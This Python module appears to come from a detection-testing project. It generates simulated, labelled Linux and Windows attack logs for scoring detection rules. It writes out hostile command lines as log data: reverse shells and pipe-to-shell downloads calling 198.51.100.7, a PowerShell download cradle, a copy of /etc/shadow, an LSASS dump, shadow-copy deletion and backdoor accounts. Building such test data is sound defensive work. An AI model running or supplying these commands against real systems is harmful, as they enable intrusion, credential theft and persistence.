"""Attack simulator: writes SAFE, FAKE, LABELLED logs in the real raw formats.

Nothing is executed: commands are only text in a file. Attacker IPs are from the documentation
ranges (RFC 5737: 192.0.2.0/24, 198.51.100.0/24, 203.0.113.0/24), hosts are named sim-*,
and every record carries label "SIM:<scenario id>" so the evaluator knows the ground truth.

Output (default data/sim/):
  journald.jsonl  - like `journalctl -o json` (sshd, sudo)
  audit.log       - like /var/log/audit/audit.log (SYSCALL + EXECVE + PROCTITLE + EOE)
  windows.jsonl   - flat exported Windows events (Security, Sysmon, PowerShell)
  ground_truth.json

Usage: python -m minisoc.simulate [--out data/sim] [--seed 42]
"""
import argparse
import json
import random
import re
import shlex
from datetime import datetime, timedelta, timezone
from pathlib import Path

START = datetime(2026, 12, 1, 8, 0, tzinfo=timezone.utc)
LINUX_HOST, WIN_HOST = "sim-web01", "SIM-WIN10"
SYS32 = "C:\\Windows\\System32\\"
PS = SYS32 + "WindowsPowerShell\\v1.0\\powershell.exe"
B64 = "SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkA"

SPRAY_USERS = ["admin", "test", "oracle", "postgres", "ubuntu", "git", "deploy", "backup", "jenkins", "ftp"]
WIN_USERS = ["bob", "carol", "dave", "erin", "frank", "grace", "heidi", "ivan"]
LINUX_RECON = ["whoami", "id", "uname -a", "hostname", "ss -tlnp", "last", "netstat -an", "getent passwd"]

SCENARIOS = []


def scenario(sid, category, technique, expected, description):
    """category: attack | evasive | benign. expected: rules an ideal detector would fire ([] = should be quiet)."""
    def deco(fn):
        n_same = sum(s["category"] == category for s in SCENARIOS)
        SCENARIOS.append({"id": sid, "category": category, "malicious": category != "benign",
                          # every 3rd scenario of each category is held out: never look at it while tuning rules
                          "split": "test" if n_same % 3 == 2 else "tune",
                          "technique": technique, "expected_rules": expected,
                          "description": description, "run": fn})
        return fn
    return deco


def _audit_value(v):
    # auditd quotes plain strings and hex-encodes anything with spaces, quotes or non-printables
    if v and all(33 <= ord(c) <= 126 and c not in "\"'" for c in v):
        return f'"{v}"'
    return v.encode().hex().upper()


class Sim:
    def __init__(self, seed=42, start=START):
        self.rng = random.Random(seed)
        self.start = start
        self.t0 = start
        self.label = "SIM:background"
        self.journald, self.audit, self.windows = [], [], []

    def at(self, sec):
        return self.t0 + timedelta(seconds=sec)

    def ip(self, net="203.0.113"):
        return f"{net}.{self.rng.randint(2, 254)}"

    def u(self, a, b):
        return self.rng.uniform(a, b)

    # ------------------------------------------------------------ Linux journald
    def _journal(self, sec, ident, msg):
        t = self.at(sec)
        self.journald.append((t, json.dumps({
            "__REALTIME_TIMESTAMP": str(int(t.timestamp() * 1_000_000)), "_HOSTNAME": LINUX_HOST,
            "SYSLOG_IDENTIFIER": ident, "_PID": str(self.rng.randint(2000, 60000)),
            "MESSAGE": msg, "label": self.label})))

    def ssh(self, sec, outcome, user, ip, invalid=False, method="password"):
        port = self.rng.randint(30000, 65000)
        if outcome == "success":
            self._journal(sec, "sshd-session", f"Accepted {method} for {user} from {ip} port {port} ssh2")
            return
        if invalid:
            self._journal(sec, "sshd-session", f"Invalid user {user} from {ip} port {port}")
        inv = "invalid user " if invalid else ""
        self._journal(sec, "sshd-session", f"Failed {method} for {inv}{user} from {ip} port {port} ssh2")

    def sudo(self, sec, user, cmd, reason=None):
        head = f"{user} : {reason + ' ; ' if reason else ''}TTY=pts/0 ; PWD=/home/{user} ; USER=root ; "
        self._journal(sec, "sudo", head + f"COMMAND={cmd}")

    def sudo_pam_fail(self, sec, user):
        self._journal(sec, "sudo", f"pam_unix(sudo:auth): authentication failure; logname={user} uid=1001 "
                                   f"euid=0 tty=/dev/pts/0 ruser={user} rhost=  user={user}")

    # ------------------------------------------------------------ Linux auditd
    def exec(self, sec, cmd, user="deploy", exe=None):
        args = shlex.split(cmd) if isinstance(cmd, str) else cmd
        exe = exe or (args[0] if args[0].startswith("/") else f"/usr/bin/{args[0]}")
        t = self.at(sec)
        hdr = f"msg=audit({t.timestamp():.3f}:0):"  # serial filled in by write()
        pid = self.rng.randint(2000, 60000)
        argv = " ".join(f"a{i}={_audit_value(a)}" for i, a in enumerate(args))
        lines = [
            f'type=SYSCALL {hdr} arch=c000003e syscall=59 success=yes exit=0 ppid={pid - 1} pid={pid} '
            f'auid=1001 uid=1001 comm={_audit_value(Path(exe).name[:15])} exe={_audit_value(exe)} '
            f'node={LINUX_HOST} key="exec" label="{self.label}"\x1dAUID="{user}" UID="{user}"',
            f"type=EXECVE {hdr} argc={len(args)} {argv}",
            f"type=PROCTITLE {hdr} proctitle={chr(0).join(args).encode().hex().upper()}",
            f"type=EOE {hdr}",
        ]
        self.audit.append((t, "\n".join(lines)))

    # ------------------------------------------------------------ Windows
    def win(self, sec, eid, channel="Security", **fields):
        t = self.at(sec)
        self.windows.append((t, json.dumps({
            "EventID": eid, "TimeCreated": t.strftime("%Y-%m-%dT%H:%M:%S.%f") + "0Z",  # 7 digits, like Windows
            "Computer": WIN_HOST, "Channel": channel, **fields, "label": self.label})))

    def logon(self, sec, ok, user, ip, logon_type=3):
        self.win(sec, 4624 if ok else 4625, TargetUserName=user, IpAddress=ip, LogonType=logon_type,
                 WorkstationName="-")

    def proc(self, sec, cmdline, image, user="SIM-WIN10\\bob", parent=SYS32 + "cmd.exe", original=None):
        f = {"Image": image, "CommandLine": cmdline, "User": user, "ParentImage": parent}
        if original:
            f["OriginalFileName"] = original
        self.win(sec, 1, "Microsoft-Windows-Sysmon/Operational", **f)

    def ps_script(self, sec, text):
        self.win(sec, 4104, "Microsoft-Windows-PowerShell/Operational", ScriptBlockText=text)

    # ------------------------------------------------------------ run
    def run(self, background=250):
        order = list(SCENARIOS)
        self.rng.shuffle(order)  # attack order and spacing change with the seed
        t = self.start
        for sc in order:
            self.t0, self.label = t, f"SIM:{sc['id']}"
            sc["run"](self)
            t += timedelta(minutes=self.u(10, 45))
        self.t0, self.label = self.start, "SIM:background"
        span = (t - self.start).total_seconds()
        for _ in range(background):
            _background(self, self.rng.uniform(0, span))
        return self

    def write(self, out):
        out = Path(out)
        out.mkdir(parents=True, exist_ok=True)
        audit = [re.sub(r":\d+\):", f":{1000 + i}):", r)  # real auditd serials increase with time
                 for i, (_, r) in enumerate(sorted(self.audit, key=lambda x: x[0]))]
        (out / "audit.log").write_text("".join(r + "\n" for r in audit))
        for name, recs in (("journald.jsonl", self.journald), ("windows.jsonl", self.windows)):
            (out / name).write_text("".join(r + "\n" for _, r in sorted(recs, key=lambda x: x[0])))
        truth = [{k: v for k, v in sc.items() if k != "run"} for sc in SCENARIOS]
        truth.append({"id": "background", "category": "benign", "malicious": False, "split": "both", "technique": None,
                      "expected_rules": [], "description": "Normal day-to-day activity spread over the whole period"})
        (out / "ground_truth.json").write_text(json.dumps(truth, indent=2) + "\n")
        return out


BACKGROUND_WIN_APPS = [
    ("C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE",
     "\"C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE\" report.docx"),
    ("C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe",
     "\"C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe\""),
    (SYS32 + "notepad.exe", "notepad.exe notes.txt"),
]


def _background(s, sec):
    r = s.rng.random()
    user = s.rng.choice(["deploy", "alice", "bob"])
    if r < 0.25:
        s.ssh(sec, "success", user, f"10.0.0.{s.rng.randint(2, 40)}", method=s.rng.choice(["publickey", "password"]))
    elif r < 0.35:
        s.sudo(sec, user, s.rng.choice(["/usr/bin/dnf check-update", "/usr/bin/systemctl status nginx",
                                        "/usr/bin/journalctl -u nginx -n 50"]))
    elif r < 0.75:
        s.exec(sec, s.rng.choice(["ls -la", "git status", "git pull", "vim app.py", "python3 manage.py test",
                                  "make build", "cp config.yml config.yml.bak", "tail -n 100 app.log",
                                  "df -h", "ps aux", "grep -r TODO src"]), user=user)
    elif r < 0.9:
        image, cmd = s.rng.choice(BACKGROUND_WIN_APPS)
        s.proc(sec, cmd, image, parent="C:\\Windows\\explorer.exe")
    else:
        s.logon(sec, True, s.rng.choice(["bob", "carol"]), f"10.0.1.{s.rng.randint(2, 40)}")


# ================================================================ plain attacks

@scenario("A01", "attack", "T1110.001", ["brute_force"], "SSH brute force on root, 10-25 fast tries")
def _(s):
    ip, gap = s.ip(), s.u(1, 8)
    for i in range(s.rng.randint(10, 25)):
        s.ssh(i * gap, "failure", "root", ip)


@scenario("A02", "attack", "T1110.001/T1078", ["brute_force", "ssh_success_after_brute_force"],
          "SSH brute force on 'admin', then the password is guessed")
def _(s):
    ip, gap, n = s.ip(), s.u(1, 6), s.rng.randint(10, 20)
    for i in range(n):
        s.ssh(i * gap, "failure", "admin", ip)
    done = n * gap + s.u(5, 120)
    s.ssh(done, "success", "admin", ip)
    s.exec(done + 30, "whoami", user="admin")


@scenario("A03", "attack", "T1110.003", ["password_spraying"], "SSH password spraying, 5-9 accounts once each")
def _(s):
    ip, gap = s.ip(), s.u(5, 40)
    for i, u in enumerate(s.rng.sample(SPRAY_USERS, s.rng.randint(5, 9))):
        s.ssh(i * gap, "failure", u, ip, invalid=u in ("test", "oracle", "ubuntu", "git", "backup"))


@scenario("A04", "attack", "T1110.001/T1078", ["brute_force", "windows_success_after_brute_force"],
          "RDP brute force on Administrator, then a successful RDP logon")
def _(s):
    ip, gap, n = s.ip("198.51.100"), s.u(1, 5), s.rng.randint(10, 20)
    for i in range(n):
        s.logon(i * gap, False, "Administrator", ip, 10)
    s.logon(n * gap + s.u(5, 120), True, "Administrator", ip, 10)


@scenario("A05", "attack", "T1110.003", ["password_spraying"], "Windows password spraying over SMB, 5-8 accounts")
def _(s):
    ip, gap = s.ip("198.51.100"), s.u(10, 60)
    for i, u in enumerate(s.rng.sample(WIN_USERS, s.rng.randint(5, 8))):
        s.logon(i * gap, False, u, ip)


@scenario("A06", "attack", "T1059.004", ["reverse_shell"], "Bash reverse shell over /dev/tcp")
def _(s):
    s.exec(0, ["bash", "-c", "bash -i >& /dev/tcp/198.51.100.7/4444 0>&1"], user="www-data")


@scenario("A07", "attack", "T1059.004", ["pipe_to_shell"], "Payload downloaded and piped into bash (one sh -c)")
def _(s):
    s.exec(0, ["sh", "-c", "curl -s http://198.51.100.7/stage2.sh | bash"], user="www-data")


@scenario("A08", "attack", "T1105", ["download_to_temp"], "Tool downloaded into /dev/shm")
def _(s):
    s.exec(0, "wget -q -O /dev/shm/.kworker http://198.51.100.7/xmrig", user="www-data")
    s.exec(5, "chmod +x /dev/shm/.kworker", user="www-data")


@scenario("A09", "attack", "T1140", ["base64_decode_exec"], "Base64-hidden command decoded into bash")
def _(s):
    s.exec(0, ["sh", "-c", "echo Y3VybCBodHRwOi8vMTk4LjUxLjEwMC43L3ggfCBzaA== | base64 -d | bash"], user="www-data")


@scenario("A10", "attack", "T1003.008", ["shadow_file_access"], "Password hashes copied with sudo")
def _(s):
    s.sudo(0, "deploy", "/usr/bin/cp /etc/shadow /tmp/.s")


@scenario("A11", "attack", "T1053.003", ["cron_persistence"], "Cron job installed for persistence")
def _(s):
    s.exec(0, ["sh", "-c", "(crontab -l; echo '*/5 * * * * /dev/shm/.kworker') | crontab -"])
    s.exec(0.1, "crontab -", exe="/usr/bin/crontab")


@scenario("A12", "attack", "T1136.001", ["linux_user_created"], "Backdoor account created and added to wheel")
def _(s):
    s.sudo(0, "deploy", "/usr/sbin/useradd -m -s /bin/bash sysupdate")
    s.sudo(10, "deploy", "/usr/sbin/usermod -aG wheel sysupdate")


@scenario("A13", "attack", "T1098.004", ["ssh_authorized_keys_modified"], "Attacker key appended to authorized_keys")
def _(s):
    s.exec(0, "tee -a /home/deploy/.ssh/authorized_keys")


@scenario("A14", "attack", "T1070.003", ["log_or_history_cleared"], "Shell history deleted")
def _(s):
    s.exec(0, "rm -f /home/deploy/.bash_history")


@scenario("A15", "attack", "T1548.003", ["sudo_denied"], "Low-privilege web account tries sudo")
def _(s):
    s.sudo(0, "www-data", "/bin/bash", reason="user NOT in sudoers")


@scenario("A16", "attack", "T1033/T1082", ["discovery_burst"], "Rapid discovery right after a break-in")
def _(s):
    gap = s.u(2, 10)
    for i, c in enumerate(s.rng.sample(LINUX_RECON, s.rng.randint(5, 7))):
        s.exec(i * gap, c, user="www-data")


@scenario("A17", "attack", "T1059.001", ["encoded_powershell", "suspicious_powershell_script"],
          "Encoded PowerShell download cradle")
def _(s):
    s.proc(0, f"powershell.exe -nop -w hidden -enc {B64}", PS, parent=SYS32 + "WindowsPowerShell\\v1.0\\powershell.exe")
    s.ps_script(1, "IEX (New-Object Net.WebClient).DownloadString('http://198.51.100.7/a.ps1')")


@scenario("A18", "attack", "T1105", ["certutil_download"], "certutil used as a downloader")
def _(s):
    s.proc(0, "certutil.exe -urlcache -split -f http://198.51.100.7/beacon.exe C:\\Users\\Public\\b.exe",
           SYS32 + "certutil.exe")


@scenario("A19", "attack", "T1490", ["shadow_copy_deletion"], "Ransomware deletes shadow copies")
def _(s):
    s.proc(0, "vssadmin.exe Delete Shadows /All /Quiet", SYS32 + "vssadmin.exe")


@scenario("A20", "attack", "T1003.001", ["lsass_dump"], "LSASS dumped with comsvcs MiniDump")
def _(s):
    s.proc(0, "rundll32.exe C:\\Windows\\System32\\comsvcs.dll, MiniDump 624 C:\\Users\\Public\\l.dmp full",
           SYS32 + "rundll32.exe")


@scenario("A21", "attack", "T1070.001", ["security_log_cleared"], "Security event log cleared")
def _(s):
    s.win(0, 1102, SubjectUserName="bob")


@scenario("A22", "attack", "T1136.001", ["windows_user_created"], "Backdoor Windows account created")
def _(s):
    s.proc(0, "net user support_tmp P@ssw0rd! /add", SYS32 + "net.exe")
    s.win(1, 4720, TargetUserName="support_tmp", SubjectUserName="bob")


@scenario("A23", "attack", "T1053.005", ["scheduled_task_created"], "Scheduled task for persistence")
def _(s):
    s.proc(0, "schtasks.exe /Create /SC ONLOGON /TN OneDriveSync /TR C:\\Users\\Public\\b.exe /RL HIGHEST",
           SYS32 + "schtasks.exe")


@scenario("A24", "attack", "T1033/T1082", ["discovery_burst"], "Windows discovery burst")
def _(s):
    gap = s.u(2, 15)
    for i, (c, img) in enumerate([("whoami /all", "whoami.exe"), ("ipconfig /all", "ipconfig.exe"),
                                  ("systeminfo", "systeminfo.exe"), ("net user /domain", "net.exe"),
                                  ("nltest /dclist:corp", "nltest.exe")]):
        s.proc(i * gap, c, SYS32 + img)


@scenario("A25", "attack", "T1548.003", ["sudo_root_shell"], "Root shell opened with stolen sudo rights")
def _(s):
    s.sudo(0, "deploy", "/bin/bash")


# ================================================================ evasive attacks

@scenario("E01", "evasive", "T1110.001", ["brute_force"], "Slow brute force: 10-15 tries, 30-90 s apart")
def _(s):
    ip, n = s.ip(), s.rng.randint(10, 15)
    t = 0
    for i in range(n):
        s.ssh(t, "failure", "root", ip)
        t += s.u(30, 90)


@scenario("E02", "evasive", "T1110.003", ["password_spraying"], "Distributed spraying: each account tried from a different IP")
def _(s):
    gap = s.u(5, 30)
    for i, u in enumerate(s.rng.sample(SPRAY_USERS, s.rng.randint(6, 9))):
        s.ssh(i * gap, "failure", u, s.ip())


@scenario("E03", "evasive", "T1110.003", ["password_spraying"], "Low-and-slow spraying: 6 accounts, 2-7 min apart")
def _(s):
    ip, t = s.ip(), 0
    for u in s.rng.sample(SPRAY_USERS, 6):
        s.ssh(t, "failure", u, ip)
        t += s.u(100, 400)


@scenario("E04", "evasive", "T1059.001/T1036.003", ["encoded_powershell"],
          "Renamed powershell.exe (svchost-like name) with an encoded command")
def _(s):
    s.proc(0, f"C:\\Users\\Public\\svhost.exe -ec {B64}", "C:\\Users\\Public\\svhost.exe", original="PowerShell.EXE")


@scenario("E05", "evasive", "T1059.001", ["encoded_powershell"], "Encoded command passed with a slash: /e")
def _(s):
    s.proc(0, f"powershell.exe /e {B64}", PS)


@scenario("E06", "evasive", "T1059.006", ["reverse_shell"], "Python socket reverse shell (no /dev/tcp, no pty)")
def _(s):
    s.exec(0, ["python3", "-c", "import socket,subprocess,os;s=socket.socket();s.connect(('198.51.100.7',443));"
               "[os.dup2(s.fileno(),f) for f in (0,1,2)];subprocess.call(['/bin/sh','-i'])"], user="www-data")


@scenario("E07", "evasive", "T1059.004", ["pipe_to_shell"],
          "curl | bash typed in an interactive shell: auditd sees two separate processes")
def _(s):
    s.exec(0, "curl -s http://198.51.100.7/stage2.sh", user="www-data")
    s.exec(0.01, "bash", user="www-data")


@scenario("E08", "evasive", "T1197", ["certutil_download"], "bitsadmin used as downloader instead of certutil")
def _(s):
    s.proc(0, "bitsadmin /transfer job /download /priority high http://198.51.100.7/b.exe C:\\Users\\Public\\b.exe",
           SYS32 + "bitsadmin.exe")


@scenario("E09", "evasive", "T1070.003", ["log_or_history_cleared"], "History silenced with a symlink to /dev/null")
def _(s):
    s.exec(0, "ln -sf /dev/null /home/deploy/.bash_history")


@scenario("E10", "evasive", "T1053.006", [], "Persistence with a systemd timer (no rule covers this)")
def _(s):
    s.sudo(0, "deploy", "/usr/bin/tee /etc/systemd/system/update-check.timer")
    s.sudo(5, "deploy", "/usr/bin/systemctl enable --now update-check.timer")


@scenario("E11", "evasive", "T1490", ["shadow_copy_deletion"], "Shadow copies deleted through WMI in PowerShell")
def _(s):
    s.ps_script(0, "Get-WmiObject Win32_Shadowcopy | ForEach-Object { $_.Delete() }")


@scenario("E12", "evasive", "T1003.001", ["lsass_dump"], "comsvcs MiniDump called by ordinal (#24) from a renamed rundll32")
def _(s):
    s.proc(0, "C:\\Users\\Public\\r.exe C:\\Windows\\System32\\comsvcs.dll, #24 624 C:\\Users\\Public\\l.dmp full",
           "C:\\Users\\Public\\r.exe", original="RUNDLL32.EXE")


# ================================================================ benign look-alikes

@scenario("B01", "benign", None, [], "User mistypes SSH password 1-4 times, then logs in")
def _(s):
    n = s.rng.randint(1, 4)
    for i in range(n):
        s.ssh(i * 6, "failure", "alice", "10.0.0.15")
    s.ssh(n * 6 + 5, "success", "alice", "10.0.0.15")


@scenario("B02", "benign", None, [], "Admin runs routine sudo maintenance")
def _(s):
    s.sudo(0, "alice", "/usr/bin/dnf -y update")
    s.sudo(120, "alice", "/usr/bin/systemctl restart nginx")


@scenario("B03", "benign", None, [], "Admin opens a root shell with sudo -i")
def _(s):
    s.sudo(0, "alice", "/bin/bash")


@scenario("B04", "benign", None, [], "Developer installs Rust with the official curl | sh script")
def _(s):
    s.exec(0, ["sh", "-c", "curl --proto '=https' --tlsv1.2 -sSf https://sh.rustup.rs | sh"], user="alice")


@scenario("B05", "benign", None, [], "Admin edits crontab for nightly backups")
def _(s):
    s.exec(0, "crontab -e", user="alice")


@scenario("B06", "benign", None, [], "IT onboards a new employee account")
def _(s):
    s.sudo(0, "alice", "/usr/sbin/useradd -m newhire")


@scenario("B07", "benign", None, [], "ssh-copy-id installs the owner's own key")
def _(s):
    s.exec(0, ["sh", "-c", "umask 077; mkdir -p .ssh && cat >> .ssh/authorized_keys"], user="alice")


@scenario("B08", "benign", None, [], "Admin deletes old rotated logs to free disk space")
def _(s):
    s.sudo(0, "alice", "/usr/bin/rm -f /var/log/nginx/access.log.5.gz")


@scenario("B09", "benign", None, [], "Admin troubleshooting runs several discovery commands")
def _(s):
    gap = s.u(10, 40)
    for i, c in enumerate(s.rng.sample(["uname -r", "hostname", "ss -tlnp", "df -h", "whoami", "id", "free -m"],
                                       s.rng.randint(4, 7))):
        s.exec(i * gap, c, user="alice")


@scenario("B10", "benign", None, [], "SCCM agent runs an encoded PowerShell command")
def _(s):
    s.proc(0, f"powershell.exe -NoLogo -NonInteractive -EncodedCommand {B64}", PS,
           user="NT AUTHORITY\\SYSTEM", parent="C:\\Windows\\CCM\\CcmExec.exe")


@scenario("B11", "benign", None, [], "Browser updater registers a scheduled task")
def _(s):
    s.proc(0, "schtasks.exe /create /tn GoogleUpdateTaskMachineUA /xml C:\\Windows\\Temp\\gu.xml /f",
           SYS32 + "schtasks.exe", user="NT AUTHORITY\\SYSTEM",
           parent="C:\\Program Files (x86)\\Google\\Update\\GoogleUpdate.exe")


@scenario("B12", "benign", None, [], "User reads sensitive-looking but harmless files")
def _(s):
    s.exec(0, "cat /etc/passwd", user="bob")
    s.exec(5, "crontab -l", user="bob")
    s.exec(10, "cat /home/bob/.ssh/authorized_keys", user="bob")


@scenario("B13", "benign", None, [], "Office NAT: 3-7 staff mistype passwords from one IP")
def _(s):
    gap = s.u(30, 150)
    for i, u in enumerate(s.rng.sample(WIN_USERS, s.rng.randint(3, 7))):
        s.logon(i * gap, False, u, "10.0.1.1")
        s.logon(i * gap + 20, True, u, "10.0.1.1")


@scenario("B14", "benign", None, [], "Admin checks a port with nc -zv")
def _(s):
    s.exec(0, "nc -zv 10.0.0.5 22", user="alice")


@scenario("B15", "benign", None, [], "Admin installs Chocolatey with its official iex download script")
def _(s):
    s.ps_script(0, "iex ((New-Object System.Net.WebClient).DownloadString('https://community.chocolatey.org/install.ps1'))")


@scenario("B16", "benign", None, [], "User mistypes the sudo password once")
def _(s):
    s.sudo_pam_fail(0, "bob")
    s.sudo(8, "bob", "/usr/bin/dnf install htop")


@scenario("B17", "benign", None, [], "Admin restores a base64 backup file")
def _(s):
    s.exec(0, "base64 -d backup.b64", user="alice")


def main(argv=None):
    ap = argparse.ArgumentParser(description="Write safe, fake, labelled attack logs.")
    ap.add_argument("--out", default="data/sim")
    ap.add_argument("--seed", type=int, default=42)
    args = ap.parse_args(argv)
    sim = Sim(args.seed).run()
    out = sim.write(args.out)
    print(f"wrote {len(sim.journald)} journald, {len(sim.audit)} auditd, {len(sim.windows)} windows records "
          f"for {len(SCENARIOS)} scenarios to {out}/")


if __name__ == "__main__":
    main()
